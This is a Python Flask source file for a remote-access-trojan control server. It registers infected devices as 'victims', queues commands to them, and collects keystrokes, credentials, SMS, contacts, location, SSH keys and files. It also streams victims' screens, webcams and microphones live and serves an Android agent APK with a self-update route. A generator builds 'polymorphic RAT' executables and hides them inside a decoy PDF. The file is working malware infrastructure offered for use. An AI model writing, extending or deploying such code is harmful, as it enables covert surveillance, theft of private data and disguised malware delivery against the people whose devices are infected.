#!/usr/bin/env python3
from flask import Flask, render_template, request, jsonify, send_file, redirect, url_for, Response, make_response
from flask_socketio import SocketIO, emit
import socket, threading, datetime, json, os, base64, subprocess, shutil, hashlib, time, struct

app = Flask(__name__)
app.config['SECRET_KEY'] = 'heang_galactic_root_88867'
app.config['MAX_CONTENT_LENGTH'] = 100 * 1024 * 1024  # 100MB max upload
app.config['TEMPLATES_AUTO_RELOAD'] = True
socketio = SocketIO(app, cors_allowed_origins="*", allow_upgrades=False)

XOR_KEY = b"G4l4xyS3cr3t2026!"
HEARTBEAT_INTERVAL = 3  # seconds between PINGs (was hammering the client non-stop)
COMMAND_TIMEOUT = 30    # seconds to wait for a command response

def xor_decrypt(data):
    return bytes([data[i] ^ XOR_KEY[i % len(XOR_KEY)] for i in range(len(data))])
def xor_encrypt(data):
    return xor_decrypt(data)

def log(msg):
    ts = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    print(f"[{ts}] {msg}", flush=True)

def save_exfil_if_needed(cid, cmd, resp):
    if cmd.startswith(("KEYLOG_STOP", "GRAB_CREDS", "SCREEN", "AUDIO", "SMS", "LOCATION", "WEBCAM", "HISTORY", "SSH_GRAB", "CONTACTS", "CALL_LOGS", "SEND_SMS", "KEYLOG")):
        fname = f"exfil_{cid}_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        fpath = os.path.join(EXFIL_DIR, fname)
        with open(fpath, 'w') as f: f.write(resp)
        track_exfil(cid, fname, len(resp.encode('utf-8', errors='ignore')))
        socketio.emit('file_saved', {'id': cid, 'file': fname})
        return fname
    return None

def register_victim(cid, device_info):
    old_out = victims.get(cid, {}).get('output', [])
    victims[cid] = {
        'id': cid,
        'ip': device_info.get('ip', 'N/A'),
        'os': device_info.get('os', 'Unknown'),
        'mac': device_info.get('mac', 'N/A'),
        'hostname': device_info.get('hostname', 'N/A'),
        'browser': device_info.get('browser', 'N/A'),
        'location': device_info.get('location', 'N/A'),
        'version': device_info.get('version', 'N/A'),
        'a11y': device_info.get('a11y', 'N/A'),
        'last_seen': str(datetime.datetime.now()),
        'status': 'Active',
        'output': old_out
    }
    socketio.emit('new_victim', victims[cid])
    return victims[cid]


def update_victim_meta(cid, meta):
    """Merge lightweight device metadata (version/a11y/battery/...) into the
    victim record so the dashboard always reflects the live agent state."""
    if cid not in victims:
        return
    for k, v in meta.items():
        if v is not None and str(v) not in ('', 'N/A', 'None'):
            victims[cid][k] = v


def parse_status_meta(cid, resp):
    """Parse a STATUS response ('sdk=..|model=..|version=..|...') and store it."""
    if not resp.startswith('sdk='):
        return
    meta = {}
    for kv in resp.split('|'):
        if '=' not in kv:
            continue
        k, v = kv.split('=', 1)
        if k in ('version', 'a11y', 'batteryExempt', 'batt', 'model', 'sdk'):
            meta[k] = v
    update_victim_meta(cid, meta)

victims = {}
cmd_queue = {}
client_sockets = {}
exfil_files = {}


def track_exfil(cid, fname, size):
    exfil_files[fname] = {
        'id': cid,
        'size': size,
        'time': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
    }

# ─── Payload Directory ────────────────────────────────────────────
PAYLOAD_DIR = "./payloads"
os.makedirs(PAYLOAD_DIR, exist_ok=True)
GENERATED_PAYLOADS = "./generated"
os.makedirs(GENERATED_PAYLOADS, exist_ok=True)
EXFIL_DIR = "./exfil"
os.makedirs(EXFIL_DIR, exist_ok=True)

# ─── Client Handler ──────────────────────────────────────────────
def handle_client(conn, addr):
    client_id = None
    try:
        raw = conn.recv(8192)
        if not raw:
            log(f"[-] {addr[0]}: empty hello")
            conn.close(); return
        dec = xor_decrypt(raw).decode(errors='ignore')
        parts = dec.split('|')
        if parts[0] != "HELLO":
            log(f"[-] {addr[0]}: bad handshake: {dec[:40]}")
            conn.close(); return
        client_id = f"{addr[0]}_{parts[1]}" if len(parts)>1 else addr[0]
        
        device_info = {}
        if len(parts) > 2:
            try: device_info = json.loads(parts[2])
            except: device_info = {'os': parts[1] if len(parts)>1 else 'Unknown'}
        
        old = client_sockets.pop(client_id, None)
        if old is not None:
            try: old.close()
            except: pass
        
        device_info['ip'] = addr[0]
        register_victim(client_id, device_info)
        client_sockets[client_id] = conn
        log(f"[+] New victim: {client_id} ({addr[0]})")

        while True:
            if client_id in cmd_queue and cmd_queue[client_id]:
                cmd = cmd_queue[client_id].pop(0)
                conn.send(xor_encrypt(cmd.encode()))
                log(f"[>] {client_id}: {cmd}")
                try:
                    conn.settimeout(COMMAND_TIMEOUT)
                    resp_raw = conn.recv(8192)
                except Exception as e:
                    log(f"[!] {client_id}: no response to '{cmd}' ({e})")
                    break
                if not resp_raw:
                    log(f"[!] {client_id}: empty response to '{cmd}'")
                    break
                resp = xor_decrypt(resp_raw).decode(errors='ignore')
                victims[client_id]['output'].append(f"[{cmd}] -> {resp[:200]}...")
                log(f"[<] {client_id}: {resp[:80]}")
                socketio.emit('output_update', {'id': client_id, 'output': resp})

                save_exfil_if_needed(client_id, cmd, resp)
            else:
                conn.send(xor_encrypt(b"PING"))
                try:
                    conn.settimeout(10)
                    pong = conn.recv(1024)
                    if not pong:
                        log(f"[!] {client_id}: ping no pong")
                        break
                except Exception as e:
                    log(f"[!] {client_id}: ping error ({e})")
                    break
                victims[client_id]['last_seen'] = str(datetime.datetime.now())
                socketio.emit('heartbeat', {'id': client_id})
                time.sleep(HEARTBEAT_INTERVAL)
    except Exception as e:
        log(f"[!] {addr[0]}: handler error: {e}")
    finally:
        if client_id in client_sockets and client_sockets[client_id] is conn:
            client_sockets.pop(client_id, None)
            if client_id in victims:
                victims[client_id]['status'] = 'Dead'
                socketio.emit('victim_dead', {'id': client_id})
        try:
            conn.close()
        except:
            pass
        if client_id:
            log(f"[-] {client_id} closed")

def listener_thread():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(('0.0.0.0', 4444))
    server.listen(5)
    print("[C2] Listening on 0.0.0.0:4444 ...")
    while True:
        conn, addr = server.accept()
        threading.Thread(target=handle_client, args=(conn, addr)).start()

# ─── Routes ──────────────────────────────────────────────────────
@app.route('/')
def index():
    resp = make_response(render_template('dashboard.html'))
    resp.headers['Cache-Control'] = 'no-store, no-cache, must-revalidate, max-age=0'
    resp.headers['Pragma'] = 'no-cache'
    resp.headers['Expires'] = '0'
    return resp

@app.route('/v6')
def index_v6():
    resp = make_response(render_template('dashboard.html'))
    resp.headers['Cache-Control'] = 'no-store, no-cache, must-revalidate, max-age=0'
    resp.headers['Pragma'] = 'no-cache'
    resp.headers['Expires'] = '0'
    return resp

@app.route('/api/victims')
def api_victims():
    return jsonify(victims)

@app.route('/api/victims/<cid>', methods=['DELETE'])
def api_delete_victim(cid):
    removed = victims.pop(cid, None)
    cmd_queue.pop(cid, None)
    client_sockets.pop(cid, None)
    if removed:
        return jsonify({'status': 'removed', 'id': cid}), 200
    return jsonify({'status': 'not found', 'id': cid}), 404

@app.route('/sendcmd', methods=['POST'])
def send_cmd():
    data = request.json
    cid = data['cid']; cmd = data['cmd']
    cmd_queue.setdefault(cid, []).append(cmd)
    return jsonify({'status': 'queued'})

@app.route('/api/poll', methods=['POST'])
def api_poll():
    """HTTP-polling agent: registers the victim, returns one queued command or null."""
    try:
        data = request.json or {}
    except Exception:
        data = {}
    cid = str(data.get('id', 'unknown'))
    device_info = {
        'ip': request.remote_addr,
        'os': data.get('os', 'Unknown'),
        'mac': data.get('mac', 'N/A'),
        'hostname': data.get('hostname', 'N/A'),
        'browser': data.get('browser', 'N/A'),
        'location': data.get('location', 'N/A'),
        'version': data.get('version', 'N/A'),
        'a11y': data.get('a11y', 'N/A'),
    }
    if cid not in victims:
        register_victim(cid, device_info)
        log(f"[+] New victim (poll): {cid} ({request.remote_addr})")
    else:
        victims[cid]['last_seen'] = str(datetime.datetime.now())
        victims[cid]['status'] = 'Active'
        update_victim_meta(cid, {
            'version': data.get('version'),
            'a11y': data.get('a11y'),
        })
        socketio.emit('heartbeat', {'id': cid})

    cmd = None
    if cid in cmd_queue and cmd_queue[cid]:
        cmd = cmd_queue[cid].pop(0)
        log(f"[>] {cid}: {cmd}")
    return jsonify({'cmd': cmd})

@app.route('/api/respond', methods=['POST'])
def api_respond():
    """HTTP-polling agent returns the result of a command."""
    try:
        data = request.json or {}
    except Exception:
        data = {}
    cid = str(data.get('id', 'unknown'))
    resp = str(data.get('response', ''))
    if cid in victims:
        victims[cid]['last_seen'] = str(datetime.datetime.now())
        victims[cid]['status'] = 'Active'
    parse_status_meta(cid, resp)

    if resp.startswith('@FILE@'):
        body = resp[len('@FILE@'):]
        sep = body.find('|')
        if sep > 0:
            fname = body[:sep].strip()
            b64 = body[sep + 1:]
            try:
                raw = base64.b64decode(b64)
                fpath = os.path.join(EXFIL_DIR, fname)
                with open(fpath, 'wb') as f:
                    f.write(raw)
                track_exfil(cid, fname, len(raw))
                log(f"[<] {cid}: saved {fname} ({len(raw)} bytes)")
                if cid in victims:
                    victims[cid]['output'].append(f"[poll] saved {fname} ({len(raw)} bytes)")
                socketio.emit('output_update', {'id': cid, 'output': f"[saved {fname} — {len(raw)} bytes]"})
                socketio.emit('file_saved', {'id': cid, 'file': fname})
                return jsonify({'ok': True})
            except Exception as e:
                log(f"[!] {cid}: file decode failed: {e}")
                resp = "EXFIL_DECODE_ERROR " + str(e)
        else:
            resp = "EXFIL_BAD_FORMAT"

    if resp.startswith('@TXT@'):
        body = resp[len('@TXT@'):]
        sep = body.find('|')
        kind = body[:sep] if sep > 0 else 'TXT'
        content = body[sep + 1:] if sep > 0 else body
        fname = f"exfil_{cid}_{kind}_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        fpath = os.path.join(EXFIL_DIR, fname)
        try:
            with open(fpath, 'w') as f:
                f.write(content)
            track_exfil(cid, fname, len(content.encode('utf-8', errors='ignore')))
            log(f"[<] {cid}: saved {fname} ({len(content)} chars)")
            if cid in victims:
                victims[cid]['output'].append(f"[poll] saved {fname}")
            if kind == 'FILES':
                # Full listing for the dashboard file browser (clickable tree).
                if cid in victims:
                    victims[cid]['output'].append(f"[poll] @FILES@{content}")
                socketio.emit('output_update', {'id': cid, 'output': f"@FILES@{content}", 'files': True})
            else:
                socketio.emit('output_update', {'id': cid, 'output': f"[saved {fname}] {content[:300]}"})
            socketio.emit('file_saved', {'id': cid, 'file': fname})
            return jsonify({'ok': True})
        except Exception as e:
            log(f"[!] {cid}: txt save failed: {e}")
            resp = "EXFIL_WRITE_ERROR " + str(e)

    if cid in victims:
        victims[cid]['output'].append(f"[poll] -> {resp[:200]}...")
        socketio.emit('output_update', {'id': cid, 'output': resp})
        log(f"[<] {cid}: {resp[:80]}")
    return jsonify({'ok': True})

@app.route('/exfil/<fname>/raw')
def exfil_raw(fname):
    """Serve an exfil file inline (for browser previews)."""
    safe = os.path.basename(fname)
    p = os.path.join(EXFIL_DIR, safe)
    if os.path.exists(p):
        low = safe.lower()
        if low.endswith(('.txt', '.log')):
            return send_file(p, mimetype='text/plain; charset=utf-8')
        return send_file(p)
    return "File not found", 404

# ─── Live streaming ─────────────────────────────────────────────
# Agents push live JPEG frames to /api/stream (relayed to the dashboard
# via SocketIO) and raw 16kHz mono PCM to /api/audio (streamed back to the
# browser as a growing WAV at /live/<id>/audio.wav).

live_audio = {}  # cid -> {'buf': bytearray(), 'lock': threading.Lock()}
latest_frame = {}  # (cid, kind) -> bytes
latest_frame_ts = {}  # (cid, kind) -> epoch seconds

@app.route('/api/stream', methods=['POST'])
def api_stream():
    try:
        data = request.json or {}
    except Exception:
        data = {}
    cid = str(data.get('id', 'unknown'))
    kind = str(data.get('kind', 'screen'))
    b64 = str(data.get('b64', ''))
    if b64:
        try:
            latest_frame[(cid, kind)] = base64.b64decode(b64)
            latest_frame_ts[(cid, kind)] = time.time()
            # NOTE: no socketio live_frame broadcast — the dashboard polls
            # /api/liveframe directly; echoing every frame over the socket
            # doubled all stream bandwidth for nothing.
        except Exception:
            pass
    return jsonify({'ok': True})

@app.route('/api/liveframe/<cid>/<kind>')
def api_liveframe(cid, kind):
    """Latest JPEG for this victim/kind, never cached. The dashboard polls
    this instead of round-tripping every frame through SocketIO. Returns 204
    only when no frame has arrived for a long time (AUTO_MIRROR emits few
    frames on a static screen, so this is generous)."""
    data = latest_frame.get((cid, kind))
    ts = latest_frame_ts.get((cid, kind))
    if request.args.get('meta') == '1':
        # Lightweight poll: just the frame timestamp (~40 bytes) instead of the
        # whole JPEG. The dashboard only fetches the image when ts changes.
        return jsonify({'ts': int(ts) if ts else 0})
    if not data or not ts or time.time() - ts > 30:
        return ('', 204)
    # Screen frames are WebP, webcam frames are JPEG; serve the right type so
    # the browser decodes the blob reliably (a WebP payload labelled image/jpeg
    # can render as a broken/black image in some browsers).
    if data[:4] == b'RIFF' and data[8:12] == b'WEBP':
        mime = 'image/webp'
    else:
        mime = 'image/jpeg'
    return Response(data, mimetype=mime,
                    headers={'Cache-Control': 'no-store, no-cache, must-revalidate, max-age=0',
                             'Pragma': 'no-cache', 'X-Accel-Buffering': 'no',
                             'X-Frame-Ts': str(int(ts))})

@app.route('/api/audio', methods=['POST'])
def api_audio():
    try:
        data = request.json or {}
    except Exception:
        data = {}
    cid = str(data.get('id', 'unknown'))
    b64 = str(data.get('b64', ''))
    if not b64:
        return jsonify({'ok': False}), 400
    try:
        raw = base64.b64decode(b64)
    except Exception:
        return jsonify({'ok': False}), 400
    la = live_audio.setdefault(cid, {'buf': bytearray(), 'lock': threading.Lock()})
    with la['lock']:
        la['buf'].extend(raw)
        if len(la['buf']) > 300 * 32000:  # ~5 min of 16k mono PCM
            del la['buf'][:len(la['buf']) - 300 * 32000]
    return jsonify({'ok': True})

@app.route('/live/<cid>/audio.wav')
def live_audio_wav(cid):
    """Streaming WAV: emits a header, then appends live PCM as it arrives."""
    def gen():
        la = live_audio.setdefault(cid, {'buf': bytearray(), 'lock': threading.Lock()})
        hdr = bytearray(44)
        struct.pack_into('<4sI4s4sIHHIIHH4sI', hdr, 0,
            b'RIFF', 0xFFFFFFFF, b'WAVE', b'fmt ', 16, 1, 1, 16000, 32000, 2, 16,
            b'data', 0xFFFFFFFF)
        yield bytes(hdr)
        # Send ~0.25s of silence right after the header so the <audio>
        # element loads metadata and starts playing immediately, even
        # before the first real PCM chunk arrives. Without this the
        # player sits at 0:00 and never recovers on a quiet start.
        yield bytes(8000)
        with la['lock']:
            # Join at the live edge: skip stale buffered audio so a new
            # listener hears now, not minutes of accumulated PCM.
            offset = max(0, len(la['buf']) - 32000)  # ~1s behind live
        chunk = b''
        while True:
            with la['lock']:
                buf = la['buf']
                # After the 5-min trim the buffer shrinks: jump back to the
                # live edge instead of re-playing old data from offset 0.
                if len(buf) < offset:
                    offset = max(0, len(buf) - 32000)
                if len(buf) > offset:
                    chunk = bytes(buf[offset:])
                    offset = len(buf)
            if chunk:
                yield chunk
                chunk = b''
            time.sleep(0.02)
    return Response(gen(), mimetype='audio/wav',
                    headers={'Cache-Control': 'no-cache', 'X-Accel-Buffering': 'no'})

@app.route('/download/<filename>')
def download_file(filename):
    fpath = os.path.join(EXFIL_DIR, filename)
    if os.path.exists(fpath):
        return send_file(fpath, as_attachment=True)
    return "File not found", 404

@app.route('/api/exfil')
def api_exfil():
    """List saved exfiltration files with metadata."""
    try:
        for fn in os.listdir(EXFIL_DIR):
            p = os.path.join(EXFIL_DIR, fn)
            if os.path.isfile(p):
                m = exfil_files.setdefault(fn, {})
                m['size'] = os.path.getsize(p)
                m['time'] = m.get('time') or datetime.datetime.fromtimestamp(
                    os.path.getmtime(p)).strftime('%Y-%m-%d %H:%M:%S')
    except Exception:
        pass
    return jsonify(exfil_files)

@app.route('/api/exfil/<fname>', methods=['DELETE'])
def api_exfil_delete(fname):
    safe = os.path.basename(fname)
    p = os.path.join(EXFIL_DIR, safe)
    if os.path.exists(p):
        try:
            os.remove(p)
            exfil_files.pop(safe, None)
            return jsonify({'ok': True})
        except Exception as e:
            return jsonify({'ok': False, 'error': str(e)}), 500
    exfil_files.pop(safe, None)
    return jsonify({'ok': False, 'error': 'not found'}), 404

@app.route('/payload/<payload_name>')
def serve_payload(payload_name):
    try:
        return send_file(f"{PAYLOAD_DIR}/{payload_name}", as_attachment=True)
    except:
        return "Payload not found", 404

@app.route('/payloads')
def list_payloads():
    files = os.listdir(PAYLOAD_DIR)
    return jsonify({'payloads': files})

# ---- agent self-update -------------------------------------------------
APK_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'android_wrapper/build')

def _latest_apk():
    try:
        # The agent passes ?variant=testonly when it's installed with the
        # testOnly flag (adb -t). Android refuses to update a testOnly app
        # with a non-testOnly APK, so we must serve the matching variant.
        variant = request.args.get('variant', 'plain')
        if variant == 'testonly':
            return os.path.join(APK_DIR, 'HeaNg-Agent-testonly.apk')
        return os.path.join(APK_DIR, 'HeaNg-Agent-plain.apk')
    except Exception:
        return os.path.join(APK_DIR, 'HeaNg-Agent-plain.apk')

@app.route('/update.apk')
def serve_update_apk():
    p = _latest_apk()
    if not p or not os.path.exists(p):
        return "No agent APK built yet", 404
    return send_file(p, mimetype='application/vnd.android.package-archive',
                     as_attachment=True, download_name='Agent.apk')

@app.route('/api/check_update')
def api_check_update():
    vc = 0
    vf = os.path.join(APK_DIR, 'version.txt')
    try:
        if os.path.exists(vf):
            vc = int(open(vf).read().strip().split('=')[1])
    except Exception:
        vc = 0
    return jsonify({'version': vc, 'url': '/update.apk'})

@app.route('/upload_payload', methods=['POST'])
def upload_payload():
    if 'file' not in request.files:
        return jsonify({'error': 'No file'}), 400
    file = request.files['file']
    if file.filename == '':
        return jsonify({'error': 'No filename'}), 400
    file.save(f"{PAYLOAD_DIR}/{file.filename}")
    return jsonify({'status': 'uploaded', 'filename': file.filename})

@app.route('/generate_payload', methods=['POST'])
def generate_payload():
    """Generate a new polymorphic RAT payload on demand"""
    data = request.json
    c2_domain = data.get('domain', 'your-domain.com')
    output_name = data.get('name', 'rat_beast')
    
    # Run the generator script
    try:
        result = subprocess.run([
            'python3', 'generate_rat.py',
            '--domain', c2_domain,
            '--output', output_name
        ], capture_output=True, text=True, timeout=60)
        
        if result.returncode == 0:
            src = f"{output_name}.exe"
            dst = f"{PAYLOAD_DIR}/{output_name}.exe"
            if os.path.exists(src):
                shutil.move(src, dst)
                # Also create a PDF disguised version
                with open(dst, 'rb') as f:
                    data = f.read()
                # Create PDF wrapper
                pdf_wrapper = f"""%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R >>
endobj
2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj
3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>
endobj
4 0 obj
<< /Length 50 >>
stream
BT /F1 12 Tf 100 700 Td (Please view this document) Tj ET
endstream
endobj
xref
0 5
0000000000 65535 f 
0000000015 00000 n 
0000000066 00000 n 
0000000121 00000 n 
0000000192 00000 n 
trailer
<< /Size 5 /Root 1 0 R >>
startxref
260
%%EOF"""
                # Embed the RAT at the end of the PDF
                with open(f"{PAYLOAD_DIR}/{output_name}.pdf", 'wb') as f:
                    f.write(pdf_wrapper.encode())
                    f.write(b"\n\n%RAT_START%\n")
                    f.write(data)
                return jsonify({
                    'status': 'success',
                    'filename': f"{output_name}.exe",
                    'pdf_filename': f"{output_name}.pdf",
                    'url': f"/payload/{output_name}.exe",
                    'pdf_url': f"/payload/{output_name}.pdf"
                })
        return jsonify({'status': 'error', 'message': result.stderr}), 500
    except Exception as e:
        return jsonify({'status': 'error', 'message': str(e)}), 500

@app.route('/send_payload', methods=['POST'])
def send_payload_to_victim():
    """Send a payload directly to a victim via the RAT"""
    data = request.json
    cid = data['cid']
    payload_url = data['payload_url']
    
    cmd = f"DOWNLOAD {payload_url}"
    cmd_queue.setdefault(cid, []).append(cmd)
    
    return jsonify({'status': 'queued', 'command': cmd})

threading.Thread(target=listener_thread, daemon=True).start()

def _parse_last_seen(s):
    for fmt in ('%Y-%m-%d %H:%M:%S.%f', '%Y-%m-%d %H:%M:%S'):
        try:
            return datetime.datetime.strptime(s, fmt)
        except ValueError:
            continue
    return None

def reaper_thread():
    while True:
        time.sleep(10)
        now = datetime.datetime.now()
        for cid, v in list(victims.items()):
            if v.get('status') != 'Active':
                continue
            last = _parse_last_seen(v.get('last_seen', ''))
            if last is None:
                continue
            if (now - last).total_seconds() > 60:
                v['status'] = 'Dead'
                socketio.emit('victim_dead', {'id': cid})
                log(f"[-] {cid} marked dead (no poll for 60s)")

threading.Thread(target=reaper_thread, daemon=True).start()

if __name__ == '__main__':
    # waitress (threaded, HTTP keep-alive) instead of the werkzeug dev server:
    # the agent POSTs one JPEG per frame, and werkzeug's "Connection: close"
    # forced a fresh TLS handshake through the tunnel for every frame (a big
    # per-frame latency cost that capped the live stream around ~10fps).
    from waitress import serve
    serve(app, host='0.0.0.0', port=5000, threads=16)
